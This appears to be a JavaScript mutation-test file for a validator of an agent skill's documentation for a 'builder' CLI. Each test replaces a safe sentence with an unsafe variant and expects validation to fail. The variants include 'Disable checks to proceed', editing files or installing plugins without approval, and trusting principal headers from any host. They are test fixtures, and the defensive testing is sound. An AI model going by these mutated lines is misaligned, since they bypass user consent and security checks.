  ['uploading dist without its manifest', 'references/source-and-manifest.md',
    'Do not upload only `dist` unless', 'Always upload only `dist`', /static source manifest preservation/],
  ['inventing a cause for static publication failures', 'references/operations.md',
    'do not infer a whole-repository upload, file-count/size limit, timeout, or port problem',
    'assume a file-count limit or port problem', /static failure evidence boundary/],
  ['retired sample path', 'references/source-and-manifest.md',
    '## Combined shape', 'Use samples/nodejs-web as the app root.\n\n## Combined shape', /Retired sample distribution path/],
  ['removed public ownership', 'SKILL.md',
    'public repository is the maintained customer skill home', 'CLI checkout owns this skill', /public skill ownership/],
  ['removed manifest capability discovery', 'references/prerequisites.md',
    'builder manifest --help', 'builder config --help', /manifest capability discovery/],
  ['missing capability fallback', 'references/prerequisites.md',
    'If validation or a flag is unavailable', 'Whether commands exist or not', /missing validation capability/],
  ['standalone analyzer prerequisite', 'references/prerequisites.md',
    'analyzer is included in the archive and does not require a separate installation',
    'analyzer requires a separate installation', /bundled analyzer prerequisite/],
  ['runtime required for all commands', 'references/prerequisites.md',
    'Login, initialization, and deployment work without .NET', 'Every CLI command requires .NET', /optional manifest runtime/],
  ['SDK instead of runtime prerequisite', 'references/prerequisites.md',
    'a .NET SDK is not required', 'a .NET SDK is required', /runtime versus SDK prerequisite/],
  ['validation made mandatory for setup', 'references/prerequisites.md',
    'Local validation is optional; it is not a prerequisite for app setup',
    'Local validation is required before app setup', /optional local validation/],
  ['validation claimed to edit the manifest', 'references/prerequisites.md',
    'does not create or modify it', 'creates and modifies it', /shipped validation scope/],
  ['manifest edits without approval', 'references/source-and-manifest.md',
    'show the exact diff and obtain approval before changing files',
    'change files immediately', /manifest edit approval/],
  ['validation executing repository code', 'references/source-and-manifest.md',
    'without changing files or executing repository code',
    'while executing repository code', /read-only manifest validation/],
  ['missing shipped validation command', 'references/source-and-manifest.md',
    'builder manifest validate "<app-source-root>" --json',
    'Check the manifest manually', /Missing shipped manifest command/],
  ['validator bypass', 'references/source-and-manifest.md',
    'Do not disable validation or suppress reported diagnostics', 'Disable checks to proceed', /validator bypass protection/],
  ['missing analyzer failure envelope', 'references/source-and-manifest.md',
    'BuilderAnalyzerFailed', 'AlwaysReady', /analyzer error envelope/],
  ['unapproved build execution', 'references/source-and-manifest.md',
    'Docker/Oryx: explain the execution and obtain approval first', 'Docker/Oryx: execute immediately', /manifest build consent/],
  ['creation automatically writing a manifest', 'references/deployment.md',
    'It does not automatically analyze or modify `builder.yaml`', 'It automatically writes `builder.yaml`', /noninvasive creation/],
  ['yes approving autodetected values', 'references/deployment.md',
    '`--yes` cannot approve autodetected values', '`--yes` approves all autodetected values', /init explicit noninteractive values/],
  ['blocking init source gates', 'references/deployment.md',
    'does not require a local manifest, a clean worktree, or a local commit matching the pushed branch',
    'requires a manifest and a clean worktree', /init source contract/],
  ['requiring a tenant in basic sign-in', 'references/prerequisites.md',
    'builder login', 'builder login --tenant "<tenant-id>"', /customer login default/],
  ['removing the init Git worktree prerequisite', 'references/deployment.md',
    'inside an initialized Git worktree', 'from any directory', /init Git worktree/],
  ['treating GitHub login as a checkout', 'references/deployment.md',
    'GitHub sign-in does not select a local repository', 'GitHub sign-in selects a local repository',
    /source login directory boundary/],
  ['initializing the home directory', 'references/deployment.md',
    'Do not initialize Git in your home directory', 'Initialize Git in your home directory',
    /home-directory protection/],
  ['positional app name', 'references/deployment.md',
    'builder app deploy --name "<app-name>"', 'builder app deploy "<app-name>"', /App command requires --name/],
  ['missing variable capability check', 'references/operations.md',
    'builder app version-config variables --help', 'builder app --help', /variable capability discovery/],
  ['variable values exposed by reads', 'references/operations.md',
    'Reads show names, not values', 'Reads expose values', /variable read boundary/],
  ['anonymous headers qualifying authenticated identities', 'references/operations.md',
    'does not qualify authenticated principal injection, group claims, access rules, or universal unforgeability',
    'qualifies authenticated identity and universal unforgeability', /anonymous header evidence scope/],
  ['trusting principal headers outside Builder', 'references/operations.md',
    'Do not treat headers supplied to localhost or another host as trusted Builder identity',
    'Trust principal headers on localhost and every host', /principal header trust boundary/],
  ['variable write without approval', 'references/operations.md',
    'obtain approval before writing', 'write without approval', /variable write approval/],
  ['variable edit automatically deploying', 'references/operations.md',
    'Do not deploy automatically after a variable edit', 'Deploy automatically after every variable edit', /variable deployment scope/],
  ['unsupported variable input flag', 'references/operations.md',
    '--settings "@<settings-json-path>"', '--file "<settings-json-path>"', /Missing variable input flags/],
  ['duplicate skill installation route', 'SKILL.md',
    '## Before acting', 'Run builder skills install first.\n\n## Before acting', /Duplicate skill installer/],
  ['blocking users who decline the skill', 'SKILL.md',
    'if the user skips or declines it, continue using the public docs',
    'if the user declines it, stop all app work', /optional skill continuation/],
  ['agent installing plugins without approval', 'SKILL.md',
    "never run marketplace or plugin installation commands without the user's approval for the exact host and installation scope",
    'automatically install the plugin before app work', /skill installation consent/],
];

for (const file of ['docs/agent-plugin.md', 'docs/getting-started.md']) {
  for (const [name, before, after, expected] of [
    ['declined installation stops docs-only use',
      'If you skip or decline skill installation, continue with the public manifest',
      'If you decline skill installation, stop app work', /declined skill continuation/],
    ['installation authorized by app work',
      'must obtain your approval for the exact host and installation scope',
      'may install automatically after a deployment request', /explicit plugin installation consent/],
  ]) {
    test(`rejects ${name} in ${file}`, (t) => {
      const directory = fixture(t);
      const path = resolve(directory, file);
      const content = readFileSync(path, 'utf8');
      assert(content.includes(before), `Mutation target not found: ${before}`);
      writeFileSync(path, content.replace(before, after));
      assert.throws(() => validatePlugin(directory), expected);
    });
  }
}

for (const [name, before, after, expected] of [
  ['requiring a skill for CLI-only use', 'no agent skill is required', 'the agent skill is required',
    /CLI-only onboarding boundary/],
  ['claiming creation generates the manifest', 'builder app create` does not generate it',
    'builder app create` generates it', /novice manifest authoring boundary/],
  ['optional ZIP manifest', 'ZIP uploads always require',
    'ZIP uploads never require', /novice ZIP manifest boundary/],
  ['confusing source with build output', 'build output is a different location',
    'build output is always the source root', /novice source\/output distinction/],
  ['skipping deployed route verification', 'valid manifest or successful build is not proof that the app serves correctly',
    'valid manifest proves the app serves correctly', /novice deployed verification boundary/],
]) {
  test(`rejects novice onboarding regression: ${name}`, (t) => {
    const directory = fixture(t);
    const path = resolve(directory, 'docs/getting-started.md');
    const content = readFileSync(path, 'utf8');
    assert(content.includes(before), `Mutation target not found: ${before}`);
    writeFileSync(path, content.replace(before, after));
    assert.throws(() => validatePlugin(directory), expected);
  });
}

for (const [name, path, before, after, expected] of unsafeGuidance) {
  test(`rejects ${name}`, (t) => {
    const directory = fixture(t);
    const file = resolve(directory, skillRoot, path);
    const content = readFileSync(file, 'utf8');
    assert(content.includes(before), `Mutation target not found: ${before}`);
    writeFileSync(file, content.replace(before, after));
    assert.throws(() => validatePlugin(directory), expected);
  });
}
